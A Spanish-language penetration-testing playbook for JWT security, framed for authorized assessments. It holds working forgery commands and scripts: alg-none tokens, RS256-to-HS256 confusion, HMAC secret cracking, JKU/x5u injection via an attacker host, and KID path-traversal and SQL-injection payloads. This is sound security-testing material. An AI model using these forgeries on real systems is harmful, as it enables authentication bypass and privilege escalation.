---
name: pruebas-de-seguridad-en-tokens-jwt
description: Evalúa implementaciones de JSON Web Token en busca de debilidades
  criptográficas, ataques de confusión de algoritmos y vulnerabilidades de omisión
  de autorización durante evaluaciones de seguridad.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- jwt
- autenticacion
- seguridad-web
- seguridad-de-tokens
- burpsuite
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1027
---

# Pruebas de seguridad en tokens JWT

## Cuándo utilizar

- Durante pruebas de penetración autorizadas cuando la aplicación utiliza JWT para autenticación o autorización
- Al evaluar la seguridad de APIs donde los JWT se pasan como tokens Bearer o en cookies
- Para evaluar implementaciones de SSO que utilizan tokens JWT/JWS/JWE
- Al probar flujos OAuth 2.0 u OpenID Connect que emiten JWT
- Durante auditorías de seguridad de arquitecturas de microservicios que usan JWT para autenticación entre servicios

## Requisitos previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **jwt_tool**: Kit de ataques JWT (`pip install jwt_tool` o `git clone https://github.com/ticarpi/jwt_tool.git`)
- **Burp Suite Professional**: Con la extensión JSON Web Token de la BApp Store
- **Python PyJWT**: Para crear scripts de ataques JWT personalizados (`pip install pyjwt`)
- **Hashcat**: Para fuerza bruta de secretos HMAC (`apt install hashcat`)
- **jq**: Para procesamiento de JSON
- **JWT objetivo**: Un token JWT válido de la aplicación

## Flujo de trabajo

### Paso 1: Decodificar y analizar la estructura del JWT

Extraiga y examine los componentes de encabezado, carga útil y firma.

```bash
# Decode JWT parts (base64url decode)
JWT="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"

# Decode header
echo "$JWT" | cut -d. -f1 | base64 -d 2>/dev/null | jq .
# Output: {"alg":"HS256","typ":"JWT"}

# Decode payload
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
# Output: {"sub":"1234567890","name":"John Doe","iat":1516239022}

# Using jwt_tool for comprehensive analysis
python3 jwt_tool.py "$JWT"

# Check for sensitive data in the payload:
# - PII (email, phone, address)
# - Internal IDs or database references
# - Role/permission claims
# - Expiration times (exp, nbf, iat)
# - Issuer (iss) and audience (aud)
```

### Paso 2: Probar ataque de algoritmo None

Intente falsificar tokens configurando el algoritmo como `"none"`.

```bash
# jwt_tool algorithm none attack
python3 jwt_tool.py "$JWT" -X a

# Manual none algorithm attack
# Create header: {"alg":"none","typ":"JWT"}
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '+/' '-_')

# Create modified payload (change role to admin)
PAYLOAD=$(echo -n '{"sub":"1234567890","name":"John Doe","role":"admin","iat":1516239022}' | base64 | tr -d '=' | tr '+/' '-_')

# Construct token with empty signature
FORGED_JWT="${HEADER}.${PAYLOAD}."
echo "Forged JWT: $FORGED_JWT"

# Test the forged token
curl -s -H "Authorization: Bearer $FORGED_JWT" \
  "https://target.example.com/api/admin/users" | jq .

# Try variations: "None", "NONE", "nOnE"
for alg in none None NONE nOnE; do
  HEADER=$(echo -n "{\"alg\":\"$alg\",\"typ\":\"JWT\"}" | base64 | tr -d '=' | tr '+/' '-_')
  FORGED="${HEADER}.${PAYLOAD}."
  echo -n "alg=$alg: "
  curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $FORGED" \
    "https://target.example.com/api/admin/users"
  echo
done
```

### Paso 3: Probar confusión de algoritmos (RS256 a HS256)

Si el servidor usa RS256, intente cambiar a HS256 y firmar con la clave pública.

```bash
# Step 1: Obtain the server's public key
# Check common locations
curl -s "https://target.example.com/.well-known/jwks.json" | jq .
curl -s "https://target.example.com/.well-known/openid-configuration" | jq .jwks_uri
curl -s "https://target.example.com/oauth/certs" | jq .

# Step 2: Extract public key from JWKS
# Save the JWKS and convert to PEM format
# Use jwt_tool or openssl

# Step 3: jwt_tool key confusion attack
python3 jwt_tool.py "$JWT" -X k -pk public_key.pem

# Manual algorithm confusion attack with Python
python3 << 'PYEOF'
import jwt
import json

# Read the server's RSA public key
with open('public_key.pem', 'r') as f:
    public_key = f.read()

# Create forged payload
payload = {
    "sub": "1234567890",
    "name": "Admin User",
    "role": "admin",
    "iat": 1516239022,
    "exp": 9999999999
}

# Sign with HS256 using the RSA public key as the HMAC secret
forged_token = jwt.encode(payload, public_key, algorithm='HS256')
print(f"Forged token: {forged_token}")
PYEOF

# Test the forged token
curl -s -H "Authorization: Bearer $FORGED_TOKEN" \
  "https://target.example.com/api/admin/users"
```

### Paso 4: Fuerza bruta del secreto HMAC

Si se usa HS256, intente descifrar el secreto de firma.

```bash
# Using jwt_tool with common secrets
python3 jwt_tool.py "$JWT" -C -d /usr/share/wordlists/rockyou.txt

# Using hashcat for GPU-accelerated cracking
# Mode 16500 = JWT (HS256)
hashcat -a 0 -m 16500 "$JWT" /usr/share/wordlists/rockyou.txt

# Using john the ripper
echo "$JWT" > jwt_hash.txt
john jwt_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# If secret is found, forge arbitrary tokens
python3 << 'PYEOF'
import jwt

secret = "cracked_secret_here"
payload = {
    "sub": "1",
    "name": "Admin",
    "role": "admin",
    "exp": 9999999999
}
token = jwt.encode(payload, secret, algorithm='HS256')
print(f"Forged token: {token}")
PYEOF
```

### Paso 5: Probar manipulación e inyección de reclamos JWT

Modifique los reclamos JWT para escalar privilegios u omitir la autorización.

```bash
# Using jwt_tool for claim tampering
# Change role claim
python3 jwt_tool.py "$JWT" -T -S hs256 -p "known_secret" \
  -pc role -pv admin

# Test common claim attacks:

# 1. JKU (JWK Set URL) injection
python3 jwt_tool.py "$JWT" -X s -ju "https://attacker.example.com/jwks.json"
# Host attacker-controlled JWKS at the URL

# 2. KID (Key ID) injection
# SQL injection in kid parameter
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../dev/null" -S hs256 -p ""
# If kid is used in file path lookup, point to /dev/null (empty key)

# SQL injection via kid
python3 jwt_tool.py "$JWT" -I -hc kid -hv "' UNION SELECT 'secret' --" -S hs256 -p "secret"

# 3. x5u (X.509 URL) injection
python3 jwt_tool.py "$JWT" -X s -x5u "https://attacker.example.com/cert.pem"

# 4. Modify subject and role claims
python3 jwt_tool.py "$JWT" -T -S hs256 -p "secret" \
  -pc sub -pv "admin@target.com" \
  -pc role -pv "superadmin"
```

### Paso 6: Probar tiempo de vida y revocación del token

Evalúe el cumplimiento de la expiración del token y las capacidades de revocación.

```bash
# Test expired token acceptance
python3 << 'PYEOF'
import jwt
import time

secret = "known_secret"
# Create token that expired 1 hour ago
payload = {
    "sub": "user123",
    "role": "user",
    "exp": int(time.time()) - 3600,
    "iat": int(time.time()) - 7200
}
expired_token = jwt.encode(payload, secret, algorithm='HS256')
print(f"Expired token: {expired_token}")
PYEOF

curl -s -H "Authorization: Bearer $EXPIRED_TOKEN" \
  "https://target.example.com/api/profile" -w "%{http_code}"

# Test token with far-future expiration
python3 << 'PYEOF'
import jwt

secret = "known_secret"
payload = {
    "sub": "user123",
    "role": "user",
    "exp": 32503680000  # Year 3000
}
long_lived = jwt.encode(payload, secret, algorithm='HS256')
print(f"Long-lived token: {long_lived}")
PYEOF

# Test token reuse after logout
# 1. Capture JWT before logout
# 2. Log out (call /auth/logout)
# 3. Try using the captured JWT again
curl -s -H "Authorization: Bearer $PRE_LOGOUT_TOKEN" \
  "https://target.example.com/api/profile" -w "%{http_code}"
# If 200, tokens are not revoked on logout

# Test token reuse after password change
# Similar test: capture JWT, change password, reuse old JWT
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| **Ataque de algoritmo None** | Eliminar la verificación de firma configurando `alg` en `none` |
| **Confusión de algoritmos** | Cambiar de RS256 a HS256 y firmar con la clave pública como secreto HMAC |
| **Fuerza bruta HMAC** | Descifrar secretos de firma HS256 débiles usando diccionarios o fuerza bruta |
| **Inyección JKU/x5u** | Apuntar las URL del encabezado JWT a servidores de claves controlados por el atacante |
| **Inyección KID** | Explotar inyección SQL o traversal de rutas en el parámetro de encabezado Key ID |
| **Manipulación de reclamos** | Modificar reclamos de la carga útil (role, sub, permissions) tras comprometer la clave de firma |
| **Revocación de tokens** | La capacidad (o incapacidad) de invalidar tokens antes de su expiración |
| **JWE vs JWS** | JSON Web Encryption (confidencialidad) frente a JSON Web Signature (integridad) |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **jwt_tool** | Kit completo de pruebas JWT con módulos de ataque automatizados |
| **Burp JWT Editor** | Extensión de Burp Suite para manipulación JWT en tiempo real |
| **Hashcat** | Fuerza bruta acelerada por GPU para secretos HMAC (modo 16500) |
| **John the Ripper** | Descifrado de secretos JWT basado en CPU |
| **PyJWT** | Biblioteca de Python para creación y manipulación programática de JWT |
| **jwt.io** | Decodificador JWT en línea para análisis rápido (no pegue tokens de producción) |

## Escenarios comunes

### Escenario 1: Omisión por algoritmo None
La biblioteca JWT acepta tokens `"alg":"none"`, permitiendo a cualquier usuario falsificar tokens de administrador simplemente eliminando la firma y cambiando el encabezado del algoritmo.

### Escenario 2: Secreto HMAC débil
La aplicación usa HS256 con una palabra de diccionario como secreto de firma. Hashcat descifra el secreto en minutos, permitiendo la falsificación total de tokens y la suplantación de administradores.

### Escenario 3: Confusión de algoritmos en SSO
Un proveedor SSO usa RS256 pero la aplicación consumidora también acepta HS256. El atacante firma un token falsificado con la clave pública RSA disponible públicamente usando HS256.

### Escenario 4: Inyección SQL en KID
El parámetro de encabezado `kid` se usa en una consulta SQL para buscar claves de firma. Inyectar `' UNION SELECT 'attacker_secret' --` permite al atacante controlar la clave de firma.

## Formato de salida

```
## JWT Security Finding

**Vulnerability**: JWT Algorithm Confusion (RS256 to HS256)
**Severity**: Critical (CVSS 9.8)
**Location**: Authorization header across all API endpoints
**OWASP Category**: A02:2021 - Cryptographic Failures

### JWT Configuration
| Property | Value |
|----------|-------|
| Algorithm | RS256 (also accepts HS256) |
| Issuer | auth.target.example.com |
| Expiration | 24 hours |
| Public Key | Available at /.well-known/jwks.json |
| Revocation | Not implemented |

### Attacks Confirmed
| Attack | Result |
|--------|--------|
| Algorithm None | Blocked |
| Algorithm Confusion (RS256→HS256) | VULNERABLE |
| HMAC Brute Force | N/A (RSA) |
| KID Injection | Not present |
| Expired Token Reuse | Accepted (no revocation) |

### Impact
- Complete authentication bypass via forged admin tokens
- Any user can escalate to any role by forging JWT claims
- Tokens remain valid after logout (no server-side revocation)

### Recommendation
1. Enforce algorithm allowlisting on the server side (reject unexpected algorithms)
2. Use asymmetric algorithms (RS256/ES256) with proper key management
3. Implement token revocation via a blocklist or short expiration with refresh tokens
4. Validate all JWT claims server-side (iss, aud, exp, nbf)
5. Use a minimum key length of 256 bits for HMAC secrets
```
